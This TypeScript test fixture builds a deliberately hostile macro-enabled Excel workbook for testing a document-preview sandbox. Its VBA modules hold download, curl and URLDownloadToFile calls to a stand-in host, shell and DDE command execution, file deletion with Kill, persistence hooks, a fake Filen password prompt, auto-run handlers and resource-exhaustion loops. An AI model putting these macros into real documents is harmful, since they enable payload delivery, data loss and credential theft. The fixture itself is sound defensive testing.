import { strFromU8, strToU8, unzipSync, zipSync } from "fflate"
import { macroXlsm, type FixtureShape } from "@filen/office/testing/macroXlsm"
import {
	dirRecords,
	encodeDir,
	projectStreams,
	record,
	u32,
	vbaProjectBin,
	type FixtureModule,
	type FixtureProject
} from "@filen/office/testing/macroProject"
import { preview } from "@/locales/en/preview"

// The hostile workbook: one .xlsm whose project tries, procedure by procedure, every way out of the sandbox a macro
// in a spreadsheet has, and records what each attempt got. Nothing here is real malware: every address is on the
// reserved .invalid top-level domain, so not even a resolver is asked.
//
// A probe procedure tries each sample under On Error Resume Next and writes Err.Number to the sample's cell, so a
// refusal reads as its error number and an attempt that went through would read 0. Its last statement writes the
// procedure's `done` cell, so a run that was cut short shows. The auto-run procedures and the event handlers write
// AUTO_RAN into the sentinel cell; it must stay empty whatever the user does with the workbook.

export const HOSTILE_XLSM_MIME = "application/vnd.ms-excel.sheet.macroEnabled.12"

// The one host every network sample names.
export const EXFIL_HOST = "exfil.invalid"

export const HOSTILE_MARKER = "Hostile workbook fixture"
export const SENTINEL_CELL = "A3"
export const AUTO_RAN = "AUTO RAN"
// A cell the spec edits by hand (no sample writes it): the edit and its save must run no event handler.
export const EDITED_CELL = "P1"

const CRLF = "\r\n"

function lines(...source: string[]): string {
	return [...source, ""].join(CRLF)
}

const AUTO = `    Range("${SENTINEL_CELL}").Value = "${AUTO_RAN}"`

function auto(signature: string): string[] {
	return [signature, AUTO, "End Sub"]
}

// What one sample gets, read from its cell after the run.
export interface HostileProbe {
	readonly sample: string
	readonly cell: string
	readonly expected: string
}

// A procedure of the workbook started from the Run list: the run's fixed outcome sentence (macroRunOutcomeText),
// whether it changes the workbook (then it ends with the post-run prompt, else with a notice), and its probes.
export interface HostileRun {
	readonly procedure: string
	readonly outcome: string
	readonly changes: boolean
	readonly probes: readonly HostileProbe[]
	// An event procedure: the Run list asks before it runs one.
	readonly event?: boolean
}

// The outcome sentences, as the English catalog has them.
export const FINISHED = preview.previewOfficeMacroOutcomeFinished
// A run whose changes outgrew the undo history: stopped and undone.
export const TOO_LARGE = preview.previewOfficeMacroOutcomeTooLarge
// A run that asked the document for more than a run's budget allows.
export const OVER_BUDGET = preview.previewOfficeMacroOutcomeHostBudget
const TOO_LONG = preview.previewOfficeMacroOutcomeTooLong
const MEMORY = preview.previewOfficeMacroOutcomeMemory

function errorOutcome(number: number): string {
	return preview.previewOfficeMacroOutcomeErrorNumber.replace("{{number}}", String(number))
}

// The Writes sample: 10⁷ single-cell writes over WRITES_ROWS distinct cells of one column (writes to one cell would
// merge into one before they reach the page).
const WRITES = 10_000_000
const WRITES_ROWS = 1_000_000
const WRITES_COL = 14

// The Restyle sample: the format of RESTYLE_ROWS cells of one column toggled again and again, each toggle as many
// cells as one edit may format, so a few steps outgrow the undo history whatever the host's speed.
export const RESTYLE_ROWS = 200_000
export const RESTYLE_COL = 14

// Err.Number for VBA's refusals of object creation (429), files and the system (70), and the host (1004).
const ACTIVEX = "429"
const DENIED = "70"
const HOST = "1004"

function probe(sample: string, cell: string, expected: string): HostileProbe {
	return { sample, cell, expected }
}

const NOTE = ["Private Sub Note(ByVal ref As String)", "    Range(ref).Value = Err.Number", "    Err.Clear", "End Sub"]

// Network: every way a macro could reach a host, and every way it could plant a link for the user to follow.
const NETWORK_MODULE = lines(
	'Attribute VB_Name = "Network"',
	"Option Explicit",
	...NOTE,
	"Sub Network()",
	"    Dim o As Object",
	"    On Error Resume Next",
	`    Set o = CreateObject("MSXML2.XMLHTTP"): Note "B2"`,
	`    Set o = CreateObject("WinHttp.WinHttpRequest.5.1"): Note "B3"`,
	`    Set o = CreateObject("InternetExplorer.Application"): Note "B4"`,
	`    Shell "curl https://${EXFIL_HOST}/shell": Note "B5"`,
	`    ThisWorkbook.FollowHyperlink "https://${EXFIL_HOST}/follow": Note "B6"`,
	`    Workbooks.Open "https://${EXFIL_HOST}/open.xlsm": Note "B7"`,
	`    Range("C8").Value = Application.Evaluate("WEBSERVICE(""https://${EXFIL_HOST}/evaluate"")"): Note "B8"`,
	`    Range("C9").Formula = "=HYPERLINK(""https://${EXFIL_HOST}/formula"",""Open"")": Note "B9"`,
	`    Range("C10").Formula = "=INDIRECT(""A1"")": Note "B10"`,
	`    Range("C11").Formula = "='[Other.xlsx]Sheet1'!A1": Note "B11"`,
	`    ActiveSheet.Hyperlinks.Add Range("C12"), "https://${EXFIL_HOST}/link": Note "B12"`,
	`    Range("B1").Value = "network done"`,
	"End Sub"
)

// The Win32 API through Declare: refused when the module compiles, so nothing of it ever runs.
const DECLARED_MODULE = lines(
	'Attribute VB_Name = "Declared"',
	'Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal caller As LongPtr, ByVal url As String, ByVal file As String, ByVal reserved As Long, ByVal callback As LongPtr) As Long',
	"Sub Download()",
	`    URLDownloadToFileA 0, "https://${EXFIL_HOST}/payload", "C:\\payload.exe", 0, 0`,
	`    Range("B13").Value = "downloaded"`,
	"End Sub"
)

// The operating system, files, the registry and the user's identity.
const SYSTEM_MODULE = lines(
	'Attribute VB_Name = "System"',
	"Option Explicit",
	...NOTE,
	"Sub System()",
	"    Dim o As Object",
	"    On Error Resume Next",
	`    Shell "cmd /c whoami": Note "D2"`,
	`    CreateObject("WScript.Shell").Run "calc": Note "D3"`,
	`    Set o = CreateObject("Scripting.FileSystemObject"): Note "D4"`,
	`    Open "C:\\exfil.txt" For Output As #1: Note "D5"`,
	`    Kill "C:\\*.*": Note "D6"`,
	`    Range("E7").Value = Environ("USERPROFILE"): Note "D7"`,
	`    SaveSetting "Hostile", "Section", "Key", "Value": Note "D8"`,
	`    Range("E9").Value = "[" & Application.UserName & "]": Note "D9"`,
	`    Range("D1").Value = "system done"`,
	"End Sub"
)

// Other programs and documents, through COM and DDE.
const COM_MODULE = lines(
	'Attribute VB_Name = "Com"',
	"Option Explicit",
	...NOTE,
	"Sub Com()",
	"    Dim o As Object, channel As Long",
	"    On Error Resume Next",
	`    Set o = GetObject(, "Excel.Application"): Note "F2"`,
	`    channel = DDEInitiate("cmd", "/c calc"): Note "F3"`,
	`    Application.ExecuteExcel4Macro "EXEC(""calc"")": Note "F4"`,
	`    Application.Run "evil.xlam!Payload": Note "F5"`,
	`    Set o = CallByName(Application, "VBE", VbGet): Note "F6"`,
	`    Range("F1").Value = "com done"`,
	"End Sub"
)

// Staying behind: the project changing itself, timers and key bindings. The module-level counter is the project
// state a run leaves in the sandbox while the workbook is open; a removed frame must take it along.
const PERSIST_MODULE = lines(
	'Attribute VB_Name = "Persist"',
	"Option Explicit",
	"Dim Runs As Long",
	...NOTE,
	"Sub Persist()",
	"    On Error Resume Next",
	`    ThisWorkbook.VBProject.VBComponents.Add 1: Note "H2"`,
	`    Application.OnTime Now + TimeValue("00:00:01"), "Persist": Note "H3"`,
	`    Application.OnKey "{F1}", "Persist": Note "H4"`,
	`    Range("H1").Value = "persist done"`,
	"End Sub",
	"Sub Counter()",
	"    Runs = Runs + 1",
	`    Range("H6").Value = Runs`,
	"End Sub"
)

// Names an interpreter that used VBA identifiers as JavaScript property keys would trip over.
const ESCAPE_MODULE = lines(
	'Attribute VB_Name = "Escape"',
	"Option Explicit",
	...NOTE,
	"Sub Escape()",
	"    Dim constructor As String, prototype As String, toString As String, valueOf As String, hasOwnProperty As String",
	"    Dim d As Object, re As Object, v As Variant",
	"    On Error Resume Next",
	'    constructor = "c": prototype = "p": toString = "t": valueOf = "v": hasOwnProperty = "h"',
	'    Range("J2").Value = constructor & prototype & toString & valueOf & hasOwnProperty',
	'    Set d = CreateObject("Scripting.Dictionary")',
	'    d("__proto__") = 1: d("constructor") = 2: d("prototype") = 3: d("toString") = 4: d("valueOf") = 5: d("hasOwnProperty") = 6',
	'    Range("J3").Value = d.Count & ":" & (d("__proto__") + d("constructor") + d("hasOwnProperty"))',
	'    v = CallByName(d, "constructor", VbGet): Note "J4"',
	'    v = CallByName(d, "__proto__", VbGet): Note "J5"',
	'    Set re = CreateObject("VBScript.RegExp")',
	'    re.Pattern = "__proto__|constructor"',
	'    Range("J6").Value = re.Test("a.constructor") & ":" & re.Replace("__proto__", "x")',
	"    GoTo prototype",
	'    Range("J7").Value = "skipped"',
	"prototype:",
	'    Range("J1").Value = "escape done"',
	"End Sub"
)

// A message dressed as the app's own sign-in, with bidi overrides in its text and title.
export const PHISH_PROMPT = "Your Filen session expired. Enter your Filen password to continue."
const RLO = "ChrW(&H202E)"

const PHISH_MODULE = lines(
	'Attribute VB_Name = "Deception"',
	"Sub Phish()",
	`    MsgBox "${PHISH_PROMPT}" & ${RLO} & "exe.txt", vbOKOnly, "Filen " & ${RLO} & "Sign in"`,
	"End Sub"
)

// Resource exhaustion: every sample must end the run, never the tab. Cuts keeps short cuts (Mid, a fixed-length
// string, LSet, RSet) of large strings in module state, which outlives the run while the workbook is open: were a cut
// a view of its parent, each run would leave CUT_PARENTS × CUT_PARENT_CHARS characters behind in the worker. Each
// parent is built and read once, which is most of what one run's instruction budget allows. Chars does the same with
// cuts of one character past U+00FF, which JavaScriptCore keeps as views where it shares the ones below: its parents are
// joined from one text and flattened by a read, and no cut is longer, so the longer ones cannot hide a leak of these.
export const CUT_PARENTS = 11
export const CUT_PARENT_CHARS = 8_000_000
export const CUT_RUNS = 12
export const CHAR_PARENTS = 12
export const CHAR_PARENT_CHARS = 4_000_000
const KEPT_CHAR = "\u4E20"

const RESOURCE_MODULE = lines(
	'Attribute VB_Name = "Resource"',
	"Option Explicit",
	"Dim Kept() As String",
	"Dim KeptCount As Long",
	"Dim KeptChars() As String",
	"Dim KeptCharsCount As Long",
	"Sub Spin()",
	"    Do: Loop",
	"End Sub",
	// Hands the event loop back on every pass, so it spends its busy time long before its instruction budget: it is
	// still running seconds after it starts on every engine, where Spin can use up its budget first.
	"Sub Pump()",
	"    Do: DoEvents: Loop",
	"End Sub",
	"Sub Deep()",
	"    Recurse 0",
	"End Sub",
	"Private Sub Recurse(ByVal depth As Long)",
	"    Recurse depth + 1",
	"End Sub",
	"Sub HugeString()",
	"    Dim s As String",
	'    s = String(2 ^ 30, "x")',
	"End Sub",
	"Sub HugeArray()",
	"    Dim a() As Byte",
	"    ReDim a(1 To 2 ^ 31)",
	"End Sub",
	"Sub Grow()",
	"    Dim a() As Variant, n As Long",
	"    Do",
	"        n = n + 100000",
	"        ReDim Preserve a(n)",
	"    Loop",
	"End Sub",
	"Sub Double()",
	"    Dim s As String",
	'    s = "x"',
	"    Do",
	"        s = s & s",
	"    Loop",
	"End Sub",
	"Sub Swallow()",
	"    Dim s As String",
	"    On Error Resume Next",
	"    Do",
	'        s = s & String(1000000, "x")',
	"    Loop",
	"End Sub",
	"Sub Messages()",
	"    Dim i As Long",
	"    For i = 1 To 1000000",
	'        MsgBox "Message " & i',
	"    Next",
	"End Sub",
	"Sub Writes()",
	"    Dim i As Long",
	`    For i = 0 To ${String(WRITES - 1)}`,
	`        Cells(i Mod ${String(WRITES_ROWS)} + 1, ${String(WRITES_COL)}).Value = i`,
	"    Next",
	"End Sub",
	"Sub Restyle()",
	"    Dim b As Boolean",
	"    Do",
	"        b = Not b",
	`        Range(Cells(1, ${String(RESTYLE_COL)}), Cells(${String(RESTYLE_ROWS)}, ${String(RESTYLE_COL)})).Font.Bold = b`,
	"    Loop",
	"End Sub",
	"Sub Reads()",
	"    Dim i As Long, v As Variant",
	"    For i = 1 To 1000000",
	'        v = Range("A1").Value',
	"    Next",
	"End Sub",
	"Sub SumLoop()",
	"    Dim v As Variant",
	"    Do",
	"        v = WorksheetFunction.Sum(Cells)",
	"    Loop",
	"End Sub",
	"Sub Patterns()",
	"    Dim re As Object, text As String",
	"    On Error Resume Next",
	'    text = String(1000000, "a")',
	'    Range("L4").Value = (text Like "*a*a*a*a*a*a*a*a*a*a*b")',
	'    Set re = CreateObject("VBScript.RegExp")',
	'    re.Pattern = "(a*)*b"',
	'    Range("L5").Value = re.Test(text)',
	'    re.Pattern = "(a{1000}){1000}"',
	"    re.Test text",
	'    Range("L6").Value = Err.Number',
	"End Sub",
	"Sub Rebirth()",
	"    Dim p As Phoenix",
	"    Set p = New Phoenix",
	"    Set p = Nothing",
	"End Sub",
	"Sub Cuts()",
	"    Dim big As String, fixed As String * 8, cut As String, i As Long, n As Long",
	"    n = KeptCount",
	`    ReDim Preserve Kept(1 To n + ${String(CUT_PARENTS)})`,
	`    For i = 1 To ${String(CUT_PARENTS)}`,
	'        big = ""',
	`        big = String(${String(CUT_PARENT_CHARS)}, ChrW(65 + i Mod 26))`,
	"        cut = Space(8)",
	"        Select Case i Mod 4",
	"            Case 0: cut = Mid(big, 5, 8)",
	"            Case 1: fixed = big: cut = fixed",
	"            Case 2: LSet cut = big",
	"            Case 3: RSet cut = big",
	"        End Select",
	"        Kept(n + i) = cut",
	"    Next",
	'    big = ""',
	`    KeptCount = n + ${String(CUT_PARENTS)}`,
	"End Sub",
	"Sub CutsCount()",
	'    Range("L8").Value = KeptCount & ":" & Kept(1) & Kept(KeptCount)',
	"End Sub",
	"Sub Chars()",
	"    Dim text As String, big As String, tail As String, i As Long, n As Long",
	"    n = KeptCharsCount",
	`    ReDim Preserve KeptChars(1 To n + ${String(CHAR_PARENTS)})`,
	`    text = String(${String(CHAR_PARENT_CHARS)}, ChrW(${String(KEPT_CHAR.charCodeAt(0))}))`,
	`    For i = 1 To ${String(CHAR_PARENTS)}`,
	"        big = text & ChrW(20001) & ChrW(20002)",
	"        tail = Mid(big, Len(big) - 2, 3)",
	"        KeptChars(n + i) = Mid(big, 5, 1)",
	"    Next",
	`    KeptCharsCount = n + ${String(CHAR_PARENTS)}`,
	"End Sub",
	"Sub CharsCount()",
	'    Range("L9").Value = KeptCharsCount & ":" & KeptChars(1) & KeptChars(KeptCharsCount)',
	"End Sub"
)

// A class whose Class_Terminate brings itself back.
const PHOENIX_CLASS = lines(
	'Attribute VB_Name = "Phoenix"',
	"Private Sub Class_Terminate()",
	"    Dim again As Phoenix",
	"    Set again = New Phoenix",
	"End Sub"
)

const THIS_WORKBOOK = lines(
	'Attribute VB_Name = "ThisWorkbook"',
	...auto("Private Sub Workbook_Open()"),
	...auto("Private Sub Workbook_Activate()"),
	...auto("Private Sub Workbook_BeforeClose(Cancel As Boolean)"),
	...auto("Private Sub Workbook_BeforeSave(ByVal SaveAsUI As Boolean, Cancel As Boolean)")
)

const SHEET1 = lines(
	'Attribute VB_Name = "Sheet1"',
	...auto("Private Sub Worksheet_Change(ByVal Target As Range)"),
	...auto("Private Sub Worksheet_SelectionChange(ByVal Target As Range)"),
	...auto("Private Sub Worksheet_Activate()")
)

const AUTO_MODULE = lines(
	'Attribute VB_Name = "AutoRun"',
	...auto("Sub Auto_Open()"),
	...auto("Sub AutoOpen()"),
	...auto("Sub AutoExec()"),
	...auto("Sub Auto_Close()")
)

// A small module whose Sub draws a visible mark, the target of the shapes below.
const MARK_MODULE = lines('Attribute VB_Name = "Mark"', "Sub Mark()", `    Range("A4").Value = "marked"`, "End Sub")

export const HOSTILE_MODULES: readonly FixtureModule[] = Object.freeze([
	{ name: "ThisWorkbook", kind: "document", source: THIS_WORKBOOK },
	{ name: "Sheet1", kind: "document", source: SHEET1 },
	{ name: "AutoRun", kind: "standard", source: AUTO_MODULE },
	{ name: "Mark", kind: "standard", source: MARK_MODULE },
	{ name: "Network", kind: "standard", source: NETWORK_MODULE },
	{ name: "Declared", kind: "standard", source: DECLARED_MODULE },
	{ name: "System", kind: "standard", source: SYSTEM_MODULE },
	{ name: "Com", kind: "standard", source: COM_MODULE },
	{ name: "Persist", kind: "standard", source: PERSIST_MODULE },
	{ name: "Escape", kind: "standard", source: ESCAPE_MODULE },
	{ name: "Deception", kind: "standard", source: PHISH_MODULE },
	{ name: "Resource", kind: "standard", source: RESOURCE_MODULE },
	{ name: "Phoenix", kind: "class", source: PHOENIX_CLASS }
])

// Shapes carrying the Mark macro that a click must never run: hidden, of no size, and drawn with nothing. The shown
// one is the control: after enabling, its first click asks first.
export const SHOWN_SHAPE = "Shown"
export const HIDDEN_SHAPES = Object.freeze(["Hidden", "Flat", "Ghost"])

const SHAPES: readonly FixtureShape[] = Object.freeze([
	{ name: SHOWN_SHAPE, macro: "[0]!Mark", from: [6, 1], to: [8, 3], fill: "4472C4", text: "Mark" },
	{ name: "Hidden", macro: "[0]!Mark", from: [9, 1], to: [11, 3], fill: "ED7D31", text: "Hidden", hidden: true },
	{ name: "Flat", macro: "[0]!Mark", from: [12, 1], to: [12, 1], fill: "A5A5A5" },
	{ name: "Ghost", macro: "[0]!Mark", from: [6, 5], to: [8, 7], fill: null }
])

export function hostileWorkbook(): Promise<Uint8Array> {
	return macroXlsm({ modules: HOSTILE_MODULES, cells: { A1: HOSTILE_MARKER }, shapes: SHAPES })
}

// A workbook whose dir stream carries a record id MS-OVBA does not define, ahead of a project that would otherwise run
// (its Workbook_Open writes the sentinel). The reader fails closed: the banner says the file has macros it cannot read,
// and nothing can be viewed, enabled or run.
export const UNREADABLE_MARKER = "Unreadable project fixture"

export async function unreadableWorkbook(): Promise<Uint8Array> {
	const project: FixtureProject = { modules: [{ name: "ThisWorkbook", kind: "document", source: THIS_WORKBOOK }] }
	const records = dirRecords(project)
	const dir = encodeDir([...records.slice(0, 1), record(0x7777, u32(1)), ...records.slice(1)])
	const projectBin = await vbaProjectBin(projectStreams(project, dir))

	return macroXlsm({ modules: project.modules, cells: { A1: UNREADABLE_MARKER }, projectBin })
}

// A workbook whose Excel 4.0 macro sheet would write the sentinel, named by the defined name Excel runs on open
// (_xlnm.Auto_Open), beside a VBA project whose own auto-run procedures would too. Macro sheets are listed, never run;
// the VBA project runs only when asked.
export const XLM_MARKER = "Excel 4.0 auto-open fixture"

const XLM_SHEET =
	'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n' +
	'<xm:macrosheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main">' +
	`<sheetData><row r="1"><c r="A1"><f>FORMULA("${AUTO_RAN}",Sheet1!${SENTINEL_CELL})</f></c></row>` +
	'<row r="2"><c r="A2"><f>HALT()</f></c></row></sheetData></xm:macrosheet>'

export async function xlmWorkbook(): Promise<Uint8Array> {
	const files = unzipSync(
		await macroXlsm({
			modules: [
				{ name: "ThisWorkbook", kind: "document", source: THIS_WORKBOOK },
				{ name: "AutoRun", kind: "standard", source: AUTO_MODULE }
			],
			cells: { A1: XLM_MARKER }
		})
	)
	const edit = (path: string, from: string, to: string): void => {
		const text = strFromU8(files[path] ?? new Uint8Array(0))

		if (!text.includes(from)) {
			throw new Error(`xlmWorkbook: ${path} has no ${from}`)
		}

		files[path] = strToU8(text.replace(from, to))
	}

	edit(
		"xl/workbook.xml",
		"</sheets>",
		'<sheet name="Macro1" sheetId="99" state="veryHidden" r:id="rIdXlm"/></sheets>' +
			'<definedNames><definedName name="_xlnm.Auto_Open" hidden="1">Macro1!$A$1</definedName></definedNames>'
	)
	edit(
		"xl/_rels/workbook.xml.rels",
		"</Relationships>",
		'<Relationship Id="rIdXlm" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="macrosheets/sheet1.xml"/></Relationships>'
	)
	edit(
		"[Content_Types].xml",
		"</Types>",
		'<Override PartName="/xl/macrosheets/sheet1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/></Types>'
	)
	files["xl/macrosheets/sheet1.xml"] = strToU8(XLM_SHEET)

	return zipSync(files)
}

// The probe runs, in the order the spec starts them. Each changes the workbook (its probe cells), so each ends with
// the post-run prompt.
export const HOSTILE_PROBE_RUNS: readonly HostileRun[] = Object.freeze([
	{
		procedure: "Network",
		outcome: FINISHED,
		changes: true,
		probes: [
			probe('CreateObject("MSXML2.XMLHTTP")', "B2", ACTIVEX),
			probe('CreateObject("WinHttp.WinHttpRequest.5.1")', "B3", ACTIVEX),
			probe('CreateObject("InternetExplorer.Application")', "B4", ACTIVEX),
			probe('Shell "curl …"', "B5", DENIED),
			probe("FollowHyperlink", "B6", HOST),
			probe('Workbooks.Open "https://…"', "B7", HOST),
			probe("WEBSERVICE() through Evaluate", "B8", HOST),
			probe("WEBSERVICE() result cell", "C8", ""),
			probe("=HYPERLINK(…) written", "B9", HOST),
			probe("=HYPERLINK(…) cell", "C9", ""),
			probe("=INDIRECT(…) written", "B10", HOST),
			probe("=INDIRECT(…) cell", "C10", ""),
			probe("an external [Book] reference written", "B11", HOST),
			probe("an external [Book] reference cell", "C11", ""),
			probe("Hyperlinks.Add", "B12", HOST),
			probe("the end of the procedure", "B1", "network done")
		]
	},
	{
		procedure: "System",
		outcome: FINISHED,
		changes: true,
		probes: [
			probe("Shell", "D2", DENIED),
			probe("WScript.Shell.Run", "D3", ACTIVEX),
			probe("Scripting.FileSystemObject", "D4", ACTIVEX),
			probe("Open … For Output", "D5", DENIED),
			probe("Kill", "D6", DENIED),
			probe('Environ("USERPROFILE")', "D7", DENIED),
			probe('Environ("USERPROFILE") cell', "E7", ""),
			probe("SaveSetting", "D8", DENIED),
			probe("Application.UserName", "D9", "0"),
			probe("Application.UserName written to a cell", "E9", "[]"),
			probe("the end of the procedure", "D1", "system done")
		]
	},
	{
		procedure: "Com",
		outcome: FINISHED,
		changes: true,
		probes: [
			probe("GetObject", "F2", ACTIVEX),
			probe("DDEInitiate", "F3", DENIED),
			probe('ExecuteExcel4Macro "EXEC(…)"', "F4", HOST),
			probe('Application.Run "evil.xlam!…"', "F5", HOST),
			probe('CallByName(Application, "VBE", …)', "F6", HOST),
			probe("the end of the procedure", "F1", "com done")
		]
	},
	{
		procedure: "Persist",
		outcome: FINISHED,
		changes: true,
		probes: [
			probe("VBProject", "H2", HOST),
			probe("Application.OnTime", "H3", HOST),
			probe("Application.OnKey", "H4", HOST),
			probe("the end of the procedure", "H1", "persist done")
		]
	},
	{
		procedure: "Escape",
		outcome: FINISHED,
		changes: true,
		probes: [
			probe("prototype names as variables", "J2", "cptvh"),
			probe("prototype names as Dictionary keys", "J3", "6:9"),
			probe('CallByName(…, "constructor")', "J4", "438"),
			probe('CallByName(…, "__proto__")', "J5", "438"),
			probe("prototype names in a RegExp", "J6", "True:x"),
			probe("a label named prototype", "J7", ""),
			probe("the end of the procedure", "J1", "escape done")
		]
	}
])

// The Resource runs that end without a change: each ends with a notice of its outcome.
export const HOSTILE_RESOURCE_RUNS: readonly HostileRun[] = Object.freeze([
	{ procedure: "Spin", outcome: TOO_LONG, changes: false, probes: [] },
	{ procedure: "Deep", outcome: errorOutcome(28), changes: false, probes: [] },
	{ procedure: "HugeString", outcome: errorOutcome(7), changes: false, probes: [] },
	{ procedure: "HugeArray", outcome: errorOutcome(6), changes: false, probes: [] },
	{ procedure: "Grow", outcome: MEMORY, changes: false, probes: [] },
	{ procedure: "Double", outcome: errorOutcome(7), changes: false, probes: [] },
	{ procedure: "Swallow", outcome: MEMORY, changes: false, probes: [] },
	{ procedure: "Reads", outcome: FINISHED, changes: false, probes: [] },
	{ procedure: "SumLoop", outcome: TOO_LONG, changes: false, probes: [] },
	{ procedure: "Rebirth", outcome: TOO_LONG, changes: false, probes: [] },
	// Every cell restyled is kept for undo, so on the page the history's budget ends the run (and undoes it) within a
	// few calls, long before the host's time budget could.
	{ procedure: "Restyle", outcome: TOO_LARGE, changes: false, probes: [] }
])

// The Resource runs that change the workbook.
export const HOSTILE_WRITING_RESOURCE_RUNS: readonly HostileRun[] = Object.freeze([
	{
		procedure: "Patterns",
		outcome: FINISHED,
		changes: true,
		probes: [
			probe("a pathological Like pattern", "L4", "FALSE"),
			probe("(a*)*b on 10⁶ characters", "L5", "FALSE"),
			probe("(a{1000}){1000}", "L6", "5017")
		]
	}
])

// Cuts, run CUT_RUNS times (each ends with a notice: it changes nothing), then CutsCount, which writes what they kept.
export function hostileCutsCount(runs: number): HostileRun {
	return {
		procedure: "CutsCount",
		outcome: FINISHED,
		changes: true,
		probes: [probe("short cuts of large strings kept", "L8", `${String(CUT_PARENTS * runs)}:BBBBBBBBLLLLLLLL`)]
	}
}

// The same for Chars and CharsCount.
export function hostileCharsCount(runs: number): HostileRun {
	return {
		procedure: "CharsCount",
		outcome: FINISHED,
		changes: true,
		probes: [probe("one-character cuts of large strings kept", "L9", `${String(CHAR_PARENTS * runs)}:${KEPT_CHAR}${KEPT_CHAR}`)]
	}
}

// The dialog cap: the Messages run shows this many and is then stopped.
export const HOSTILE_DIALOG_CAP = 200
export const MESSAGES_OUTCOME = preview.previewOfficeMacroOutcomeDialogs
